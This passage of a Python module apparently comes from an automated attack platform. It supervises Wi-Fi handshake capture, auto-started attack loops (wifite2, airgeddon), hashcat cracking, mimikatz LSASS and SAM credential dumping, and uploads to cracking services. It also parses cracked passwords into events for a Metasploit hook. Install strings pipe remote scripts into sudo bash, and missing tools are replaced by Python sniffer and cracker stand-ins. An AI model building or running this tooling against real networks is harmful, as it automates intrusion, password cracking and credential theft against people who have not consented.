            "raw": line,
        }
    if len(parts) == 3:
        return {
            "ssid": parts[1],
            "passwd": parts[2],
            "key": f"{parts[1]}|{parts[2]}",
            "mac": parts[0],
            "client": "",
            "source": source,
            "raw": line,
        }
    if len(parts) == 2:
        return {
            "ssid": parts[0],
            "passwd": parts[1],
            "key": f"{parts[0]}|{parts[1]}",
            "mac": "",
            "client": "",
            "source": source,
            "raw": line,
        }
    return None


def _potfile_paths(paths: dict) -> list[Path]:
    candidates: list[Path] = []
    for directory in (Path(paths["handshakes"]), Path(paths["run_dir"])):
        if not directory.exists():
            continue
        candidates.extend(directory.glob("*potfile*"))
        candidates.extend(directory.glob("*.potfile"))
    return sorted(set(p for p in candidates if p.is_file()))


def parse_potfiles(paths: dict, limit: int = 20) -> list[dict]:
    """Return newest-first cracked credentials from every potfile."""
    files = _potfile_paths(paths)
    files.sort(key=lambda p: p.stat().st_mtime if p.exists() else 0, reverse=True)
    cracks: list[dict] = []
    seen: set = set()
    for path in files:
        try:
            lines = path.read_text(encoding="utf-8", errors="replace").splitlines()
        except OSError:
            continue
        for raw in reversed(lines):
            parsed = parse_potfile_line(raw, source=path.name)
            if not parsed:
                continue
            key = (parsed.get("ssid"), parsed.get("passwd"))
            if key in seen:
                continue
            seen.add(key)
            cracks.append(parsed)
            if len(cracks) >= limit:
                return cracks
    return cracks


# Structured crack/handshake events for the Metasploit automation hook

_PCAP_SOURCE_TOKENS = (
    ("bettercap", "bettercap"),
    ("kismet", "kismet"),
    ("wifite", "wifite2"),
    ("airgeddon", "airgeddon"),
    ("airodump", "airodump"),
    ("marauder", "marauder"),
    ("metasploit", "metasploit"),
    ("mimikatz", "mimikatz"),
)


def pcap_source(name: str) -> tuple[str, bool]:
    """Map a capture file name to (source engine, is_standin)."""
    stem = Path(name).stem.lower()
    standin = "standin" in stem
    for token, engine in _PCAP_SOURCE_TOKENS:
        if token in stem:
            return engine, standin
    base = stem.split("-")[0].split("_")[0]
    return (base or "capture"), standin


def potfile_source(name: str) -> str:
    """Map a potfile name to the engine that writes it."""
    low = Path(name).name.lower()
    if "hashcat" in low:
        return "hashcat"
    if "wpa-sec" in low or "wpa_sec" in low:
        return "wpa_sec"
    if "onlinehashcrack" in low or "ohc" in low:
        return "onlinehashcrack"
    if "wigle" in low:
        return "wigle"
    if "mimikatz" in low or "pypykatz" in low:
        return "mimikatz"
    if "hcxpcapng" in low or "hcxtools" in low:
        return "hcxtools"
    return Path(name).name.split(".")[0] or "potfile"


def collect_metasploit_events(paths: dict) -> list[dict]:
    """Structured crack/handshake events, oldest first, deduplicated by id.

    One event per capture file (id `handshake:<file>`) and one per cracked
    credential (id `crack:<ssid>|<passwd>`, the same key the A2C brain uses).
    Each event carries the source engine, crack key, the pcap + hcxtools
    22000 (hccapx) paths and the record timestamp (file mtime), so a separate
    consumer can act on new captures without importing anything from here.
    """
    pmkid = Path(paths["pmkid"])
    hash_path = str(pmkid) if pmkid.exists() else ""
    captures = []
    for path in _capture_files(paths):
        if path.suffix.lower() in (".pcap", ".pcapng", ".cap"):
            captures.append(path)
    captures.sort(key=lambda p: (p.stat().st_mtime if p.exists() else 0.0, p.name))
    newest_pcap = str(captures[-1]) if captures else ""
    events: list[dict] = []
    for path in captures:
        source, standin = pcap_source(path.name)
        try:
            stamp = path.stat().st_mtime
        except OSError:
            stamp = 0.0
        events.append({
            "id": f"handshake:{path.name}",
            "kind": "handshake",
            "source": source,
            "source_engine": source,
            "standin": standin,
            "crack_key": "",
            "ssid": "",
            "passwd": "",
            "pcap": str(path),
            "hccapx": hash_path,
            "timestamp": stamp,
        })
    for potfile in _potfile_paths(paths):
        try:
            lines = potfile.read_text(encoding="utf-8", errors="replace").splitlines()
            stamp = potfile.stat().st_mtime
        except OSError:
            continue
        source = potfile_source(potfile.name)
        for raw in lines:
            parsed = parse_potfile_line(raw, source=potfile.name)
            if not parsed:
                continue
            crack_key = f"{parsed.get('ssid', '')}|{parsed.get('passwd', '')}"
            events.append({
                "id": f"crack:{crack_key}",
                "kind": "crack",
                "source": source,
                "source_engine": source,
                "standin": False,
                "crack_key": crack_key,
                "ssid": parsed.get("ssid", ""),
                "passwd": parsed.get("passwd", ""),
                "mac": parsed.get("mac", ""),
                "pcap": newest_pcap,
                "hccapx": hash_path,
                "potfile": str(potfile),
                "timestamp": stamp,
            })
    unique: dict[str, dict] = {}
    for event in events:
        unique.setdefault(event["id"], event)
    return sorted(unique.values(), key=lambda e: (float(e.get("timestamp") or 0.0), e["id"]))


# Python stand-ins for engines whose native binary is absent

def _standin_sniffer(cfg: dict, env: dict, filename: str) -> dict:
    store = env["store"]
    name = env["name"]
    sniffer = store.get(name)
    handshakes = Path(env["paths"]["handshakes"])
    if sniffer is None:
        handshakes.mkdir(parents=True, exist_ok=True)
        sniffer = standins.Sniffer(
            env["iface"], handshakes / filename,
            hop=bool(cfg.get("hop", True)),
        )
        sniffer.start()
        store[name] = sniffer
    stats = sniffer.stats()
    err = str(stats.get("error") or "")
    if stats["frames"]:
        note = "" if getattr(sniffer, "monitor", True) else " (not monitor mode)"
        detail = f"Python sniffer on {env['iface']}: {stats['frames']} frames captured{note}"
        return {"detail": detail}
    if stats["mode"] == "af_packet":
        suffix = f" ({err})" if err else ""
        return {"detail": f"Python sniffer on {env['iface']}: listening for frames{suffix}"}
    return {"detail": f"Python sniffer on {env['iface']}: {err or 'starting'}"}


def _standin_bettercap(cfg: dict, env: dict) -> dict:
    return _standin_sniffer(cfg, env, "bettercap-standin.pcap")


def _standin_hcxtools(cfg: dict, env: dict) -> dict:
    paths = env["paths"]
    files = [p for p in _capture_files(paths) if p.suffix.lower() != ".22000"]
    if not files:
        return {"detail": "Python parser: no capture files yet — watching handshakes dir"}
    info = standins.convert_captures(files, paths["pmkid"])
    return {
        "detail": (
            f"Python parser: {info['lines']} hash(es) from {len(files)} capture(s) "
            f"({info['pmkid']} PMKID, {info['eapol']} EAPOL)"
        )
    }


def _standin_hashcat(cfg: dict, env: dict) -> dict:
    store = env["store"]
    name = env["name"]
    worker = store.get(name)
    if worker is None:
        paths = env["paths"]
        worker = standins.CrackWorker(
            paths["pmkid"], _wordlist(cfg, env), paths["hashcat_potfile"],
            slice_seconds=float(cfg.get("crack_slice_seconds", 4.0)),
            pcap_dir=paths["handshakes"],
        )
        worker.start()
        store[name] = worker
    stats = worker.stats()
    if stats["error"]:
        return {"detail": f"Python cracker error: {stats['error']}"}
    if stats["cracked"]:
        first = stats["cracked"][0]
        return {"detail": f"Python cracker: {stats['detail']} — cracked {first.get('ssid', '?')}"}
    return {"detail": f"Python cracker: {stats['detail'] or 'starting'}"}


def _standin_gps(cfg: dict, env: dict) -> dict:
    store = env["store"]
    name = env["name"]
    reader = store.get(name)
    if reader is None:
        try:
            port = int(cfg.get("gpsd_port") or 2947)
        except (TypeError, ValueError):
            port = 2947
        reader = standins.GpsReader(
            env["paths"]["gps_track"],
            host=str(cfg.get("gpsd_host") or "127.0.0.1"),
            port=port,
            device=cfg.get("device"),
        )
        reader.start()
        store[name] = reader
    stats = reader.stats()
    if stats["fix"]:
        return {
            "detail": (
                f"Python GPS reader ({stats['source']}): "
                f"{stats['fix']['lat']:.5f},{stats['fix']['lon']:.5f} ({stats['lines']} fixes)"
            )
        }
    return {"detail": f"Python GPS reader: {stats['error'] or 'waiting for fix'}"}


def _make_scan_standin(name: str, label: str = "Python scan"):
    def handler(cfg: dict, env: dict) -> dict:
        store = env["store"]
        scanner = store.get(name)
        if scanner is None:
            scanner = standins.ScanStandin(
                name,
                Path(env["paths"]["run_dir"]) / f"scan-{name}.json",
                iface=env["iface"],
                interval=float(cfg.get("scan_interval", 20.0)),
            )
            scanner.start()
            store[name] = scanner
        stats = scanner.stats()
        if stats["count"]:
            return {"detail": f"{label} ({stats['source']}): {stats['count']} SSID(s) seen"}
        return {"detail": f"{label}: {stats['error'] or 'starting'}"}
    return handler


class _SerialWriter:
    """Best-effort command writer for an attached ESP32 Marauder devboard."""

    def __init__(self, port: str, command: str):
        self.port = port
        self.command = command
        self.sent = False
        self.error = ""
        if os.name == "nt" and (not port or port.startswith("/dev/")):
            # C:\dev\ttyUSB0 would be a regular file on Windows, not a serial
            # port: wait for a real COM port (plug the Marauder board in).
            self.error = f"{port or 'no port'} is not a Windows serial port; use a COM port (plug in the ESP32 Marauder)"
            return
        try:
            with open(port, "ab", buffering=0) as handle:
                handle.write((command.strip() + "\n").encode("ascii", "ignore"))
            self.sent = True
        except OSError as exc:
            self.error = str(exc)

    def stop(self) -> None:
        return None

    def stats(self) -> dict:
        return {"sent": self.sent, "error": self.error}


def _standin_marauder(cfg: dict, env: dict) -> dict:
    store = env["store"]
    name = env["name"]
    port = marauder_port(cfg)
    command = str(cfg.get("command") or "scanall")
    writer = store.get(name)
    if writer is None:
        writer = _SerialWriter(port, command)
        store[name] = writer
    stats = writer.stats()
    if stats["sent"]:
        return {"detail": f"ESP32 devboard at {port}: sent '{command}'"}
    return {"detail": f"ESP32 devboard at {port}: {stats['error'] or 'no response'}"}


# Engine registry

@dataclass(frozen=True)
class EngineSpec:
    name: str
    summary: str
    binaries: tuple[str, ...]
    mode: str  # "daemon" | "periodic" | "helper"
    install: str = ""
    interval: float = 0.0
    build: Callable[[dict, dict], list[str] | None] | None = None
    handler: Callable[[dict, dict], dict] | None = None
    kind: str = "native"  # "native" | "helper" | "cloud-optional"
    standin: Callable[[dict, dict], dict] | None = None
    standin_interval: float = 15.0
    hardware_only: bool = False
    needs_iface: bool = False
    fix_cmd: str = ""
    extra_dirs: tuple[str, ...] = ()
    after: Callable[[dict, dict], dict] | None = None  # periodic post-run step
    waiting_hint: str = ""  # last_result shown when build() has no input yet
    discover: Callable[[dict], str | None] | None = None  # extra binary lookup before PATH
    boot_due: bool = False  # due at once on start + first tick; drains queued input at boot
    boot_drain: bool = True  # keep re-arming while draining queued boot input (mimikatz); False = one boot slot


ENGINES: tuple[EngineSpec, ...] = (
    EngineSpec(
        "bettercap", "WiFi recon + handshake capture (API engine)",
        ("bettercap",), "daemon",
        install="apt install bettercap", build=build_bettercap, needs_iface=True,
        standin=_standin_bettercap, standin_interval=10.0,
        fix_cmd="sudo apt-get install -y bettercap",
    ),
    EngineSpec(
        "kismet", "Passive sniffer + GPS wardriving",
        ("kismet",), "daemon",
        install="apt install kismet", build=build_kismet, needs_iface=True,
        standin=_make_scan_standin("kismet"), standin_interval=15.0,
        fix_cmd="sudo apt-get install -y kismet",
    ),
    EngineSpec(
        "wifite2", "Wifite2 automated attack loop (WPS / WPA / WPA3 / WEP)",
        ("wifite", "wifite2"), "daemon",
        install="apt install wifite (wifite2) or git clone https://github.com/kimocoder/wifite2",
        build=build_wifite2, needs_iface=True,
        standin=_make_scan_standin("wifite2"), standin_interval=15.0,
        fix_cmd=(
            "sudo apt-get install -y wifite || (sudo git clone --depth 1 "
            "https://github.com/kimocoder/wifite2 /opt/wifite2 && printf "
            "'#!/bin/sh\\nexec python3 /opt/wifite2/wifite.py \"$@\"\\n' | "
            "sudo tee /usr/local/bin/wifite2 >/dev/null && "
            "sudo chmod +x /usr/local/bin/wifite2)"
        ),
    ),
    EngineSpec(
        "airgeddon", "Airgeddon attack menu engine",
        ("airgeddon", "airgeddon.sh"), "daemon",
        install="git clone https://github.com/v1s1t0r1sh3r3/airgeddon", build=build_airgeddon, needs_iface=True,
        standin=_make_scan_standin("airgeddon"), standin_interval=15.0,
        fix_cmd="git clone https://github.com/v1s1t0r1sh3r3/airgeddon /opt/airgeddon && sudo ln -sf /opt/airgeddon/airgeddon.sh /usr/local/bin/airgeddon",
    ),
    EngineSpec(
        "airodump", "airodump-ng rolling capture + channel scan",
        ("airodump-ng",), "daemon",
        install="apt install aircrack-ng", build=build_airodump, needs_iface=True,
        standin=_make_scan_standin("airodump"), standin_interval=15.0,
        fix_cmd="sudo apt-get install -y aircrack-ng",
    ),
    EngineSpec(
        "metasploit", "Metasploit Framework console (exploit + WiFi toolkit)",
        ("msfconsole",), "daemon",
        install="curl https://raw.githubusercontent.com/rapid7/metasploit-omnibus/master/config/templates/metasploit-framework-wrappers/msfupdate.erb > /tmp/msfinstall && chmod 755 /tmp/msfinstall && sudo /tmp/msfinstall",
        build=build_metasploit,
        standin=_make_scan_standin("metasploit", "Python scan stand-in (not msfconsole)"),
        standin_interval=15.0, extra_dirs=METASPLOIT_EXTRA_DIRS,
        fix_cmd="curl -sSL https://raw.githubusercontent.com/rapid7/metasploit-omnibus/master/config/templates/metasploit-framework-wrappers/msfupdate.erb | sudo bash (or sudo apt-get install -y metasploit-framework)",
    ),
    EngineSpec(
        "mimikatz", "Windows credential dumper (LSASS dump + SAM/SYSTEM hives)",
        ("mimikatz", "mimikatz.exe", "pypykatz"), "periodic", interval=120.0,
        install=(
            "apt-get install mimikatz (Kali) or Wine + mimikatz.exe from "
            "https://github.com/gentilkiwi/mimikatz/releases (Linux: pip install pypykatz)"
        ),
        build=build_mimikatz, after=_after_mimikatz, discover=mimikatz_clone_binary,
        boot_due=True, standin=_standin_mimikatz, standin_interval=30.0,
        waiting_hint="waiting for loot: drop an LSASS .dmp or SAM+SYSTEM hives in captures/loot",
        fix_cmd=(
            "sudo apt-get install -y mimikatz || python3 -m pip install --user "
            "--break-system-packages pypykatz"
        ),
    ),
    EngineSpec(
        "marauder", "ESP32 Marauder over USB serial / Flipper",
        ("marauder",), "daemon",
        install="https://github.com/justcallmekoko/ESP32Marauder", build=build_marauder,
        kind="hardware", standin=_standin_marauder, standin_interval=10.0,
        hardware_only=True, fix_cmd="ls -l /dev/ttyUSB0",
    ),
    EngineSpec(
        "gps", "gpsd track logger (feeds webgpsmap)",
        ("gpspipe",), "daemon",
        install="apt install gpsd gpsd-clients", build=build_gps,
        standin=_standin_gps, standin_interval=10.0,
        fix_cmd="sudo apt-get install -y gpsd gpsd-clients",
    ),
    EngineSpec(
        "hcxtools", "Convert pcapng captures to hashcat 22000",
        ("hcxpcapngtool",), "periodic", interval=60.0,
        install="apt install hcxtools", build=build_hcxtools,
        standin=_standin_hcxtools, standin_interval=30.0,
        fix_cmd="sudo apt-get install -y hcxtools",
    ),
    EngineSpec(
        "hashcat", "GPU/CPU crack of 22000 hashes",
        ("hashcat",), "periodic", interval=300.0,
        install="apt install hashcat", build=build_hashcat,
        standin=_standin_hashcat, standin_interval=20.0,
        fix_cmd="sudo apt-get install -y hashcat",
    ),
    EngineSpec(
        "wpa_sec", "Upload captures to wpa-sec + fetch cracks",
        (), "helper", interval=120.0, handler=_helper_wpa_sec,
        kind="cloud-optional",
    ),
    EngineSpec(
        "onlinehashcrack", "Upload captures to onlinehashcrack",
        (), "helper", interval=300.0, handler=_helper_onlinehashcrack,
        kind="cloud-optional",
    ),
    EngineSpec(
        "webgpsmap", "Render captures + GPS fix to webgpsmap HTML",
        (), "helper", interval=30.0, handler=_helper_webgpsmap, kind="helper",
    ),
    EngineSpec(
        "wigle", "Export/upload WiGLE wardriving CSV",
        (), "helper", interval=600.0, handler=_helper_wigle, kind="helper",
    ),
    EngineSpec(
        "h4x_tools", "H4X-Tools OSINT kit (IP/WHOIS/port/username/email/leak, Wi-Fi, local users, git scrape)",
        ("h4x-tools", "h4xtools.py"), "periodic", interval=H4X_TOOLS_INTERVAL,
        install=(
            f"git clone {H4X_TOOLS_REPO}.git /opt/loki/h4x-tools && cd /opt/loki/h4x-tools && "
            "python3 -m venv .venv && .venv/bin/pip install -r requirements.txt"
        ),
        build=build_h4x_tools, after=_after_h4x_tools, discover=h4x_tools_clone_binary,
        standin=_standin_h4x_tools, standin_interval=30.0, boot_due=True, boot_drain=False,
        fix_cmd=(
            f"sudo git clone --depth 1 {H4X_TOOLS_REPO}.git /opt/loki/h4x-tools && "
            "sudo python3 -m venv /opt/loki/h4x-tools/.venv && "
            "sudo /opt/loki/h4x-tools/.venv/bin/pip install -r /opt/loki/h4x-tools/requirements.txt"
        ),
    ),
)


STATE_LABELS = {
    "running": "RUN", "ok": "RUN", "idle": "RUN", "waiting": "RUN",
    "restarting": "RUN", "pending": "RUN",
    "degraded": "DEGR", "error": "DEGR", "failed": "DEGR", "exited": "DEGR",
    "hardware": "HW",
    "disabled": "OFF", "stopped": "OFF",
}

SUMMARY_STATUS_KEYS = (
    "missing", "unconfigured", "idle", "disabled", "error", "failed",
    "waiting", "restarting", "exited", "stopped", "pending",
)


def _shorten(text: Any, limit: int = 140) -> str:
    value = str(text or "").strip().replace("\r", " ").replace("\n", " ")
    if len(value) <= limit:
        return value
    return value[: limit - 1] + "…"


# Supervisor

class CaptureEngineSupervisor:
    """Launch, restart and report every configured capture engine."""

    def __init__(
        self,
        config: dict | None = None,
        specs: tuple[EngineSpec, ...] | list[EngineSpec] | None = None,
        proc_factory: Callable[..., Any] | None = None,
        which: Callable[[str], str | None] | None = None,
        clock: Callable[[], float] | None = None,
        heal_runner: Callable[[list[str]], Any] | None = None,
        iface_dir: Path | str | None = None,
        serial_probe: Callable[[], list[str]] | None = None,
    ) -> None:
        self.config = dict(config or {})
        # Serial devices for hardware-only engines (marauder): pyserial / the
        # Windows SERIALCOMM key / /dev/ttyUSB* / /dev/ttyACM*; injectable.
        self._serial_probe = serial_probe or serial_ports
        # None = do not test interface presence (bare supervisor / non-Linux);
        # CaptureEnginesPlugin passes /sys/class/net on Linux so real runs flag a missing wlan.
        self._iface_dir: Path | None = Path(iface_dir) if iface_dir is not None else None
        self.specs = list(specs if specs is not None else ENGINES)
        self._specs_by_name = {spec.name: spec for spec in self.specs}
        self._proc_factory = proc_factory or subprocess.Popen
        self._which = which or shutil.which
        self._clock = clock or time.monotonic
        self.paths = resolve_paths(self.config)
        self.run_dir: Path = self.paths["run_dir"]
        self.iface = str(self.config.get("iface") or DEFAULT_IFACE)
        self.wordlist = str(self.config.get("wordlist") or DEFAULT_WORDLIST)
        self._procs: dict[str, Any] = {}
        self._logs: dict[str, Any] = {}
        self._uploads: dict[str, set] = {}
        self._standin_objects: dict[str, Any] = {}
        self._status: dict[str, dict] = {
            spec.name: self._blank(spec) for spec in self.specs
        }
        self._started = False
        self._lock = threading.RLock()
        self._heal_runner = heal_runner
        self._heal_thread: threading.Thread | None = None
        self._heal_report: dict = {"ran": False, "detail": "not started", "fixed": []}
        # Structured crack/handshake events for the msf automation consumer.
        self._msf_events: list[dict] = []
        self._msf_event_ids: set = set()
        self._msf_signature: tuple | None = None
        # mimikatz /opt/loki clone discovery (1 s cache for the published state).
        self._clone_cache: dict = {"at": 0.0, "key": None, "value": None}
        # Boot slot for boot_due engines (mimikatz): due at once on start and on
        # the first tick, then re-armed at once while the boot drain lasts.
        self._boot_first_tick = True
        self._boot_drain: set[str] = set()
        # h4x_tools clone discovery (same 1 s cache).
        self._h4x_cache: dict = {"at": 0.0, "key": None, "value": None}

    @staticmethod
    def _blank(spec: EngineSpec) -> dict:
        return {
            "name": spec.name,
            "summary": spec.summary,
            "mode": spec.mode,
            "kind": spec.kind,
            "status": "pending",
            "binary": "",
            "pid": None,
            "runs": 0,
            "restarts": 0,
            "last_exit": None,
            "last_error": None,
            "last_run": None,
            "next_run": None,
            "last_result": None,
            "command": [],
            "install": spec.install,
            "fix_cmd": spec.fix_cmd,
            "standin": False,
            "standin_label": "",
            "retry_count": 0,
            "hardware_only": bool(spec.hardware_only),
        }

    def _engine_cfg(self, name: str) -> dict:
        engines = self.config.get("engines")
        if isinstance(engines, dict):
            section = engines.get(name)
            if isinstance(section, dict):
                return section
        return {}

    def _mimikatz_clone(self) -> dict:
        """Clone discovery for the mimikatz row (1 s cache for published state)."""
        cfg = self._engine_cfg("mimikatz")
        try:
            key = tuple(str(path) for path, _source in mimikatz_clone_roots(cfg))
        except Exception:
            key = ()
        now = time.monotonic()
        cache = self._clone_cache
        if (
            cache.get("key") == key
            and cache.get("value") is not None
            and (now - float(cache.get("at") or 0.0)) < 1.0
        ):
            return dict(cache["value"])
        try:
            value = mimikatz_clone_info(cfg)
        except Exception:
            logger.debug("mimikatz clone discovery failed", exc_info=True)
            value = {"found": False}
        self._clone_cache = {"at": now, "key": key, "value": value}
        return dict(value)

    def _h4x_tools_clone(self) -> dict:
        """Clone discovery for the h4x_tools row (1 s cache for published state)."""
        cfg = self._engine_cfg("h4x_tools")
        try:
            key = tuple(str(path) for path, _source in h4x_tools_clone_roots(cfg))
        except Exception:
            key = ()
        now = time.monotonic()
        cache = self._h4x_cache
        if (
            cache.get("key") == key
            and cache.get("value") is not None
            and (now - float(cache.get("at") or 0.0)) < 1.0
        ):
            return dict(cache["value"])
        try:
            value = h4x_tools_clone_info(cfg)
        except Exception:
            logger.debug("h4x_tools clone discovery failed", exc_info=True)
            value = {"found": False}
        self._h4x_cache = {"at": now, "key": key, "value": value}
        return dict(value)

    def _env(self, spec: EngineSpec, cfg: dict, binary: str) -> dict:
        return {
            "binary": binary,
            "iface": self.iface,
            "wordlist": self.wordlist,
            "paths": self.paths,
            "run_dir": str(self.run_dir),
            "config": cfg,
            "uploaded": self._uploads.setdefault(spec.name, set()),
            "store": self._standin_objects,
            "name": spec.name,
        }

    def _resolve_binary(self, spec: EngineSpec, cfg: dict) -> str | None:
        explicit = cfg.get("bin")
        if explicit:
            return str(explicit)
        if spec.discover is not None:
            try:
                found = spec.discover(cfg)
            except Exception:
                logger.debug("Binary discovery for %s failed", spec.name, exc_info=True)
                found = None
            if found:
                # Freshly discovered clone binary: drop the clone info cache
                # so the published state names the clone source right away.
                self._clone_cache = {"at": 0.0, "key": None, "value": None}
                return str(found)
        for candidate in spec.binaries:
            found = self._which(candidate)
            if found:
                return found
        # Late installs that are not on PATH yet (e.g. /opt/metasploit-framework/bin).
        for directory in spec.extra_dirs:
            for candidate in spec.binaries:
                path = Path(directory) / candidate
                if path.exists():
                    return str(path)
        return None

    def _auto_start(self, spec: EngineSpec, cfg: dict) -> bool:
        if not self.config.get("enabled", True):
            return False
        if cfg.get("enabled") is False:
            return False
        return bool(cfg.get("auto_start", self.config.get("auto_start", True)))

    def _iface_name(self, cfg: dict) -> str:
        return str(cfg.get("iface") or self.iface)

    def _iface_present(self, iface: str) -> bool:
        if self._iface_dir is None:
            return True
        return bool(iface) and (self._iface_dir / iface).exists()

    def _hardware_present(self, spec: EngineSpec, cfg: dict) -> bool:
        if not spec.hardware_only:
            return True
        port = str(cfg.get("port") or "/dev/ttyUSB0")
        if port and Path(port).exists():
            return True
        try:
            return bool(self._serial_probe())
        except Exception:
            return False

    # lifecycle

    def start(self, now: float | None = None) -> None:
        now = self._clock() if now is None else now
        self._started = True
        missing_binaries: list[str] = []
        try:
            # bettercap, airodump and kismet write their captures here; create it before launch.
            self.paths["handshakes"].mkdir(parents=True, exist_ok=True)
        except OSError:
            logger.debug("Could not create handshakes dir %s", self.paths["handshakes"], exc_info=True)
        with self._lock:
            self._boot_first_tick = True
            self._boot_drain = set()
            self._clone_cache = {"at": 0.0, "key": None, "value": None}
            for spec in self.specs:
                st = self._status[spec.name]
                st["retry_count"] = 0
                cfg = self._engine_cfg(spec.name)
                if not self.config.get("enabled", True) or cfg.get("enabled") is False:
                    st["status"] = "disabled"
                    continue
                if spec.mode == "helper":
                    if self._auto_start(spec, cfg):
                        st["status"] = "idle"
                        st["next_run"] = now
                    continue
                if spec.needs_iface and not self._iface_present(self._iface_name(cfg)):
                    iface = self._iface_name(cfg)
                    st["iface_missing"] = iface
                    if not self._auto_start(spec, cfg):
                        st["status"] = "idle"
                    elif spec.standin is not None:
                        self._activate_standin(spec, cfg, st, now)
                    else:
                        st["status"] = "degraded"
                        st["next_run"] = now + spec.standin_interval
                    continue
                if spec.hardware_only and not self._hardware_present(spec, cfg):
                    binary = self._resolve_binary(spec, cfg)
                    st["binary"] = binary or ""
                    if binary and self._auto_start(spec, cfg) and self._launch(spec, cfg, binary, now):
                        continue
                    st["status"] = "hardware"
                    st["next_run"] = now + float(cfg.get("hardware_recheck", 10.0))
                    continue
                binary = self._resolve_binary(spec, cfg)
                st["binary"] = binary or ""
                if not binary:
                    missing_binaries.append(spec.name)
                    if not self._auto_start(spec, cfg):
                        st["status"] = "idle"
                        continue
                    if spec.standin is not None:
                        self._activate_standin(spec, cfg, st, now)
                    else:
                        st["status"] = "degraded"
                        st["standin"] = True
                        st["last_result"] = f"{spec.name} binary absent; no Python fallback"
                        st["next_run"] = now + spec.standin_interval
                    continue
                if not self._auto_start(spec, cfg):
                    st["status"] = "idle"
                    continue
                if not self._launch(spec, cfg, binary, now) and st["status"] == "waiting":
                    st["next_run"] = now + self._retry_delay(spec, cfg)
            self._arm_boot_due(now)
        self._maybe_self_heal(missing_binaries)

    def _arm_boot_due(self, now: float) -> None:
        """Give boot_due engines (mimikatz) a slot at once: next_run = now.

        start() and the first tick both treat them as due -- the periodic
        interval never delays the boot run -- and a finished run re-arms at
        once while the boot drain lasts, so queued loot is parsed on the way
        up.  A due attempt that finds no input ends the drain.
        """
        for spec in self.specs:
            if not spec.boot_due:
                continue
            st = self._status.get(spec.name)
            if st is None or st.get("status") in ("disabled", "stopped", "hardware"):
                continue
            cfg = self._engine_cfg(spec.name)
            if not self._auto_start(spec, cfg):
                continue
            if spec.boot_drain:
                self._boot_drain.add(spec.name)
            if st.get("status") in ("waiting", "idle", "restarting", "degraded"):
                due = st.get("next_run")
                if due is None or float(due) > now:
                    st["next_run"] = now

    def _retry_delay(self, spec: EngineSpec, cfg: dict) -> float:
        try:
            return float(cfg.get("retry_interval", self.config.get("retry_interval", 15.0)))
        except (TypeError, ValueError):
            return 15.0

    def _standin_backoff(self, spec: EngineSpec, cfg: dict, attempt: int) -> float:
        """Exponential backoff for re-probing an absent binary (capped, never stops)."""
        try:
            base = float(cfg.get("standin_interval", spec.standin_interval))
        except (TypeError, ValueError):
            base = float(spec.standin_interval or 15.0)
        try:
            factor = float(cfg.get("retry_backoff", self.config.get("retry_backoff", 2.0)))
        except (TypeError, ValueError):
            factor = 2.0
        try:
            cap = float(cfg.get("retry_max_interval", self.config.get("retry_max_interval", 300.0)))
        except (TypeError, ValueError):
            cap = 300.0
        try:
            delay = base * (factor ** min(max(int(attempt), 0), 8))
        except OverflowError:
            delay = cap
        return max(1.0, min(cap, delay))

    def tick(self, now: float | None = None) -> None:
        now = self._clock() if now is None else now
        with self._lock:
            first_tick = self._boot_first_tick
            self._boot_first_tick = False
            for spec in self.specs:
                st = self._status[spec.name]
                if st["status"] in ("disabled", "stopped"):
                    continue
                cfg = self._engine_cfg(spec.name)
                if (
                    first_tick
                    and spec.boot_due
                    and spec.name in self._boot_drain
                    and st["status"] in ("waiting", "idle", "restarting", "degraded")
                ):
                    # The first tick after start() is the boot slot: due at
                    # once even if something pushed next_run past now.
                    due = st.get("next_run")
                    if due is None or float(due) > now:
                        st["next_run"] = now
                if spec.mode == "helper":
                    due = st.get("next_run")
                    if due is not None and now >= due:
                        self._run_helper(spec, cfg, now)
                    continue
                proc = self._procs.get(spec.name)
                if proc is not None:
                    rc = proc.poll()
                    if rc is None:
                        continue
                    self._reap(spec, cfg, st, rc, now)
                    continue
                if st["status"] == "hardware":
                    due = st.get("next_run")
                    if due is not None and now >= due:
                        if self._hardware_present(spec, cfg):
                            binary = self._resolve_binary(spec, cfg)
                            st["binary"] = binary or ""
                            if binary and self._launch(spec, cfg, binary, now):
                                continue
                            self._activate_standin(spec, cfg, st, now)
                        else:
                            st["next_run"] = now + float(cfg.get("hardware_recheck", 10.0))
                    continue
                if st["status"] == "degraded":
                    due = st.get("next_run")
                    if due is not None and now >= due:
                        if spec.needs_iface and st.get("iface_missing"):
                            if not self._iface_present(self._iface_name(cfg)):
                                if spec.standin is not None:
                                    self._activate_standin(spec, cfg, st, now)
                                else:
                                    st["next_run"] = now + spec.standin_interval
                                continue
                            st.pop("iface_missing", None)
                        binary = self._resolve_binary(spec, cfg)
                        if binary:
                            self._stop_standin(spec.name)
                            st["binary"] = binary
                            if not self._launch(spec, cfg, binary, now):
                                self._boot_drain.discard(spec.name)
                                self._activate_standin(spec, cfg, st, now)
                        elif spec.standin is not None:
                            self._boot_drain.discard(spec.name)
                            self._activate_standin(spec, cfg, st, now)
                        else:
                            self._boot_drain.discard(spec.name)
                            st["next_run"] = now + spec.standin_interval
                    continue
                due = st.get("next_run")
                if due is not None and now >= due and st["status"] in ("restarting", "idle", "waiting"):
                    binary = st.get("binary") or self._resolve_binary(spec, cfg)
                    if not binary:
                        self._boot_drain.discard(spec.name)
                        if spec.standin is not None:
                            self._activate_standin(spec, cfg, st, now)
                        else:
                            st["status"] = "degraded"
                            st["next_run"] = now + spec.standin_interval
                        continue
                    launched = self._launch(spec, cfg, binary, now)
                    if not launched:
                        self._boot_drain.discard(spec.name)
                    if not launched and st["status"] == "waiting":
                        st["next_run"] = now + self._retry_delay(spec, cfg)

    def stop(self) -> None:
        with self._lock:
            for name, proc in list(self._procs.items()):
                try:
                    proc.terminate()
                    try:
                        proc.wait(timeout=2)
                    except Exception:
                        kill = getattr(proc, "kill", None)
                        if callable(kill):
                            kill()
                except Exception:
                    logger.debug("Failed terminating %s", name, exc_info=True)
                self._close_log(name)
                st = self._status.get(name)
                if st is not None:
                    st["pid"] = None
                    st["next_run"] = None
            self._procs.clear()
            for name in list(self._standin_objects):
                self._stop_standin(name)
            self._standin_objects.clear()
            for st in self._status.values():
                if st["status"] == "disabled":
                    continue
                st["status"] = "stopped"
                st["pid"] = None
                st["next_run"] = None
            self._boot_drain.clear()
            self._boot_first_tick = False

    # launching

    def _launch(self, spec: EngineSpec, cfg: dict, binary: str, now: float | None = None) -> bool:
        now = self._clock() if now is None else now
        st = self._status[spec.name]
        self._stop_standin(spec.name)
        st["standin"] = False
        st["standin_label"] = ""
        st["retry_count"] = 0
        env = self._env(spec, cfg, binary)
        try:
